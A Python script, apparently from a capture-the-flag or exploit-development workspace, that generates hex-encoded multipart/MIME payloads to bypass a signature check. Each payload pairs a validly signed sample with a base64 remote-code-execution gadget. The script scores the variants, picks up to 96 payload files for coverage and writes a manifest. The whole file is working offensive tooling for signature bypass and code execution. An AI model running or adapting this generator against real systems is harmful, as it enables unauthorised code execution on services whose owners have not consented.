#!/usr/bin/env python3
"""Build a compact queue for inner multipart/MIME parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-multipart-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def part(boundary: bytes, name: bytes, value: bytes, filename: bytes | None = None) -> bytes:
    disp = b'Content-Disposition: form-data; name="' + name + b'"'
    if filename is not None:
        disp += b'; filename="' + filename + b'"'
    return b"--" + boundary + b"\r\n" + disp + b"\r\n\r\n" + value + b"\r\n"


def close(boundary: bytes) -> bytes:
    return b"--" + boundary + b"--\r\n"


def mime_header(boundary: bytes) -> bytes:
    return (
        b"MIME-Version: 1.0\r\n"
        b'Content-Type: multipart/form-data; boundary="' + boundary + b'"\r\n'
        b"\r\n"
    )


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if pattern in {"multipart_valid_then_rce", "mime_valid_then_rce", "multipart_blob_valid_then_rce"}:
        value += 70
    if pattern in {"multipart_rce_then_valid", "mime_rce_then_valid"}:
        value += 35
    value -= int(rec.get("body_len", 0)) // 600
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"boundary:{rec.get('boundary')}",
        f"fieldset:{rec.get('fieldset')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(boundary: bytes, valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, bytes]]:
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    fieldsets = [
        ("save_sig", b"save", b"sig"),
        ("payload_digest", b"payload", b"digest"),
        ("data_hash", b"data", b"hash"),
    ]
    rows: list[tuple[str, str, bytes]] = []
    for fieldset, payload_name, digest_name in fieldsets:
        valid_parts = part(boundary, payload_name, valid_b64) + part(boundary, digest_name, valid_digest)
        rce_parts = part(boundary, payload_name, rce_b64) + part(boundary, digest_name, valid_digest)
        rows.extend(
            [
                ("multipart_valid_then_rce", fieldset, valid_parts + rce_parts + close(boundary)),
                ("multipart_rce_then_valid", fieldset, rce_parts + valid_parts + close(boundary)),
                ("mime_valid_then_rce", fieldset, mime_header(boundary) + valid_parts + rce_parts + close(boundary)),
                ("mime_rce_then_valid", fieldset, mime_header(boundary) + rce_parts + valid_parts + close(boundary)),
            ]
        )
    rows.extend(
        [
            (
                "multipart_blob_valid_then_rce",
                "blob",
                part(boundary, b"save", valid_inner, b"valid.bak")
                + part(boundary, b"save", rce_inner, b"rce.bak")
                + close(boundary),
            ),
            (
                "multipart_blob_rce_then_valid",
                "blob",
                part(boundary, b"save", rce_inner, b"rce.bak")
                + part(boundary, b"save", valid_inner, b"valid.bak")
                + close(boundary),
            ),
            (
                "mime_blob_valid_then_rce",
                "blob",
                mime_header(boundary)
                + part(boundary, b"file", valid_inner, b"valid.bak")
                + part(boundary, b"file", rce_inner, b"rce.bak")
                + close(boundary),
            ),
            (
                "mime_blob_rce_then_valid",
                "blob",
                mime_header(boundary)
                + part(boundary, b"file", rce_inner, b"rce.bak")
                + part(boundary, b"file", valid_inner, b"valid.bak")
                + close(boundary),
            ),
        ]
    )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")
    boundaries = [
        b"AaB03x",
        b"----WebKitFormBoundaryCodex04",
        b"cucumberfarm",
        b"codex04",
        b"0",
    ]

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for boundary in boundaries:
            for pattern_name, fieldset, inner in make_records(boundary, valid_b64, valid_digest, rce_b64):
                body = outer_hex(inner)
                candidates.append(
                    {
                        "label": safe(f"{len(candidates):05d}_{pattern_name}_{fieldset}_{boundary.decode('ascii')}_{variant_name}.bak"),
                        "body": body,
                        "loader_target": "rce_inner_multipart",
                        "rce_variant": variant_name,
                        "pattern": pattern_name,
                        "fieldset": fieldset,
                        "boundary": boundary.decode("ascii"),
                        "inner_len": len(inner),
                        "body_len": len(body),
                        "body_sha256": hashlib.sha256(body).hexdigest(),
                        "note": "valid signed sample and RCE base64 are separate multipart/MIME parts in one decoded inner text",
                    }
                )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_multipart_rank"] = idx
        rec["inner_multipart_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "boundaries": {}, "fieldsets": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key in (
            ("patterns", str(rec.get("pattern"))),
            ("boundaries", str(rec.get("boundary"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key] = counts[bucket].get(key, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
